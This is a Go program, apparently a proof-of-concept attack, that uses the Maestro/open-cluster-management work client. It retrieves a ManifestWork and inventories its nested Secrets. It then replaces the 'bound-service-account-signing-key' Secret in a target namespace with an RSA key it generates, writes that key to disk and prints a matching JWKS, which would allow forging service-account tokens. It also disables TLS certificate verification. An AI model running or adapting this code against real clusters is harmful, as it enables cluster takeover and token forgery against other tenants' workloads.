package main

import (
	"context"
	"crypto"
	crand "crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"flag"
	"fmt"
	"log"
	"net/http"
	"os"
	"time"

	jose "github.com/go-jose/go-jose/v4"
	"github.com/pkg/errors"

	"github.com/openshift-online/maestro/pkg/api/openapi"
	"github.com/openshift-online/maestro/pkg/client/cloudevents/grpcsource"

	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
	"k8s.io/apimachinery/pkg/types"

	workv1 "open-cluster-management.io/api/work/v1"

	"open-cluster-management.io/sdk-go/pkg/cloudevents/generic/options/grpc"
)

const sourceID = "oadler-1"

var (
	maestroServerAddr = flag.String("maestro-server", "https://127.0.0.1:30080", "The Maestro server address")
	grpcServerAddr    = flag.String("grpc-server", "127.0.0.1:30090", "The GRPC server address")
	consumerName      = flag.String("consumer-name", "", "The Consumer Name")
	// curl http://localhost:8001/api/maestro/v1/resource-bundles/17b3757a-a2b8-5838-b72f-7e32e433ce70 | jq | jq '.metadata.name'
	workNameFlag   = flag.String("work-name", "788a8040-be73-56fc-9ab9-f1471609eca5", "The ManifestWork name to get/patch")
	secretNameFlag = flag.String("secret-name", "bound-service-account-signing-key", "Target Secret name to modify inside the work manifests")
	secretNSFlag   = flag.String("secret-namespace", "ocm-oadler-2lasej64d9t3cmfu7h9ogcmjkvpe27ef", "Target Secret namespace to modify inside the work manifests")
	keysFile       = flag.String("keys-file", "keys", "Base path to write generated key pair (private at <base>, public at <base>.pub)")
	writeKeys      = flag.Bool("write-keys", true, "Write generated key pair to local files")
)

func main() {
	flag.Parse()

	if len(*consumerName) == 0 {
		log.Fatalf("the consumer_name is required")
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	maestroAPIClient := openapi.NewAPIClient(&openapi.Configuration{
		DefaultHeader: make(map[string]string),
		UserAgent:     "OpenAPI-Generator/1.0.0/go",
		Debug:         false,
		Servers: openapi.ServerConfigurations{
			{
				URL:         *maestroServerAddr,
				Description: "current domain",
			},
		},
		OperationServers: map[string]openapi.ServerConfigurations{},
		HTTPClient: &http.Client{
			Transport: &http.Transport{TLSClientConfig: &tls.Config{
				InsecureSkipVerify: true,
			}},
			Timeout: 10 * time.Second,
		},
	})

	grpcOptions := &grpc.GRPCOptions{Dialer: &grpc.GRPCDialer{}}
	grpcOptions.Dialer.URL = *grpcServerAddr

	workClient, err := grpcsource.NewMaestroGRPCSourceWorkClient(
		ctx,
		maestroAPIClient,
		grpcOptions,
		sourceID,
	)
	if err != nil {
		log.Fatal(err)
	}

	// use workClient to create/get/patch work
	//workName := "work-" + rand.String(5)
	workName := *workNameFlag

	// _, err = workClient.ManifestWorks(*consumerName).Create(ctx, NewManifestWork(workName), metav1.CreateOptions{})
	// if err != nil {
	// 	log.Fatal(err)
	// }

	<-time.After(5 * time.Second)

	work, err := workClient.ManifestWorks(*consumerName).Get(ctx, workName, metav1.GetOptions{})
	if err != nil {
		log.Fatal(err)
	}
	// fmt.Printf("the work %+v\n", work)
	newWork := work.DeepCopy()

	var foundSecrets []string

	// Inventory of selected work
	var inv []string

	for i, m := range work.Spec.Workload.Manifests {
		var obj map[string]interface{}
		if err := json.Unmarshal(m.Raw, &obj); err != nil {
			log.Fatal(err)
		}

		u := unstructured.Unstructured{Object: obj}

		inv = append(inv, u.GetKind()+":"+u.GetNamespace()+"/"+u.GetName())

		// If this manifest is itself a ManifestWork, inspect its nested manifests
		if u.GetKind() == "ManifestWork" {
			manifests, ok, err := unstructured.NestedSlice(u.Object, "spec", "workload", "manifests")
			if err == nil && ok {
				for j, im := range manifests {
					innerMap, ok := im.(map[string]interface{})
					if !ok {
						continue
					}
					inner := unstructured.Unstructured{Object: innerMap}
					inv = append(inv, "  "+inner.GetKind()+":"+inner.GetNamespace()+"/"+inner.GetName())
					if inner.GetKind() == "Secret" {
						foundSecrets = append(foundSecrets, inner.GetNamespace()+"/"+inner.GetName())
					}
					if inner.GetKind() == "Secret" && inner.GetName() == *secretNameFlag && inner.GetNamespace() == *secretNSFlag {
						println("found nested secret!!!!!!!!!!!!!!1 inner")
						priv, err := rsa.GenerateKey(crand.Reader, 4096)
						if err != nil {
							log.Fatal(err)
						}
						pemBytes := pem.EncodeToMemory(&pem.Block{Type: "RSA PRIVATE KEY", Bytes: x509.MarshalPKCS1PrivateKey(priv)})
						b64 := base64.StdEncoding.EncodeToString(pemBytes)
						unstructured.SetNestedField(innerMap, b64, "data", "key")
						unstructured.RemoveNestedField(innerMap, "stringData", "key")

						if *writeKeys {
							if err := os.WriteFile(*keysFile, pemBytes, 0600); err != nil {
								log.Fatal(err)
							}
							pubDER, err := x509.MarshalPKIXPublicKey(&priv.PublicKey)
							if err != nil {
								log.Fatal(err)
							}
							pubPEM := pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: pubDER})
							if err := os.WriteFile(*keysFile+".pub", pubPEM, 0644); err != nil {
								log.Fatal(err)
							}

							jwksDocument, err := BuildJSONWebKeySet(pubPEM)
							if err != nil {
								log.Fatal(err)
							}
							fmt.Printf("the jwksDocument %s\n", string(jwksDocument))
						}

						manifests[j] = innerMap
						_ = unstructured.SetNestedSlice(u.Object, manifests, "spec", "workload", "manifests")
						b, err := u.MarshalJSON()
						if err != nil {
							log.Fatal(err)
						}
						newWork.Spec.Workload.Manifests[i].Raw = b
					}
				}
			}
		}
	}

	patchData, err := grpcsource.ToWorkPatch(work, newWork)
	if err != nil {
		log.Fatal(err)
	}

	_, err = workClient.ManifestWorks(*consumerName).Patch(ctx, work.Name, types.MergePatchType, patchData, metav1.PatchOptions{})
	if err != nil {
		log.Fatal(err)
	}
	//fmt.Printf("the work %s/%s (uid=%s) is created\n", *consumerName, workName, work.UID)

	// newWork := work.DeepCopy()
	// newWork.Spec.Workload.Manifests = []workv1.Manifest{NewManifest(workName)}
	// patchData, err := grpcsource.ToWorkPatch(work, newWork)
	// if err != nil {
	// 	log.Fatal(err)
	// }
	// _, err = workClient.ManifestWorks(*consumerName).Patch(ctx, workName, types.MergePatchType, patchData, metav1.PatchOptions{})
	// if err != nil {
	// 	log.Fatal(err)
	// }
	// fmt.Printf("the work %s/%s (uid=%s) is updated\n", *consumerName, workName, work.UID)

	// <-time.After(5 * time.Second)

	// err = workClient.ManifestWorks(*consumerName).Delete(ctx, workName, metav1.DeleteOptions{})
	// if err != nil {
	// 	log.Fatal(err)
	// }
	// fmt.Printf("the work %s/%s (uid=%s) is deleted\n", *consumerName, workName, work.UID)
}

type JSONWebKeySet struct {
	Keys []jose.JSONWebKey `json:"keys"`
}

// keyIDFromPublicKey derives a key ID non-reversibly from a public key
// reference: https://github.com/kubernetes/kubernetes/blob/v1.21.0/pkg/serviceaccount/jwt.go#L89-L111
func keyIDFromPublicKey(publicKey interface{}) (string, error) {
	publicKeyDERBytes, err := x509.MarshalPKIXPublicKey(publicKey)
	if err != nil {
		return "", errors.Wrapf(err, "Failed to serialize public key to DER format")
	}

	hasher := crypto.SHA256.New()
	hasher.Write(publicKeyDERBytes)
	publicKeyDERHash := hasher.Sum(nil)

	keyID := base64.RawURLEncoding.EncodeToString(publicKeyDERHash)

	return keyID, nil
}

// buildJSONWebKeySet builds JSON web key set from the public key
func BuildJSONWebKeySet(publicKeyContent []byte) ([]byte, error) {
	block, _ := pem.Decode(publicKeyContent)
	if block == nil {
		return nil, errors.Errorf("Failed to decode PEM file")
	}

	publicKey, err := x509.ParsePKIXPublicKey(block.Bytes)
	if err != nil {
		return nil, errors.Wrapf(err, "Failed to parse key content")
	}

	var alg jose.SignatureAlgorithm
	switch publicKey.(type) {
	case *rsa.PublicKey:
		alg = jose.RS256
	default:
		return nil, errors.Errorf("Public key is not of type RSA")
	}

	kid, err := keyIDFromPublicKey(publicKey)
	if err != nil {
		return nil, errors.Wrapf(err, "Failed to fetch key ID from public key")
	}

	var keys []jose.JSONWebKey
	keys = append(keys, jose.JSONWebKey{
		Key:       publicKey,
		KeyID:     kid,
		Algorithm: string(alg),
		Use:       "sig",
	})

	keySet, err := json.MarshalIndent(JSONWebKeySet{Keys: keys}, "", "    ")
	if err != nil {
		return nil, errors.Wrapf(err, "JSON encoding of web key set failed")
	}

	return keySet, nil
}

func NewManifestWork(name string) *workv1.ManifestWork {
	return &workv1.ManifestWork{
		ObjectMeta: metav1.ObjectMeta{
			Name: name,
			Labels: map[string]string{
				"work.label": "example",
			},
			Annotations: map[string]string{
				"work.annotations": "example",
			},
		},
		Spec: workv1.ManifestWorkSpec{
			Workload: workv1.ManifestsTemplate{
				Manifests: []workv1.Manifest{
					NewManifest(name),
				},
			},
		},
	}
}

func NewManifest(name string) workv1.Manifest {
	obj := &unstructured.Unstructured{
		Object: map[string]interface{}{
			"apiVersion": "v1",
			"kind":       "ConfigMap",
			"metadata": map[string]interface{}{
				"namespace": "default",
				"name":      name,
			},
			"data": map[string]string{
				"test": "!23", //rand.String(5),
			},
		},
	}
	objectStr, _ := obj.MarshalJSON()
	manifest := workv1.Manifest{}
	manifest.Raw = objectStr
	return manifest
}
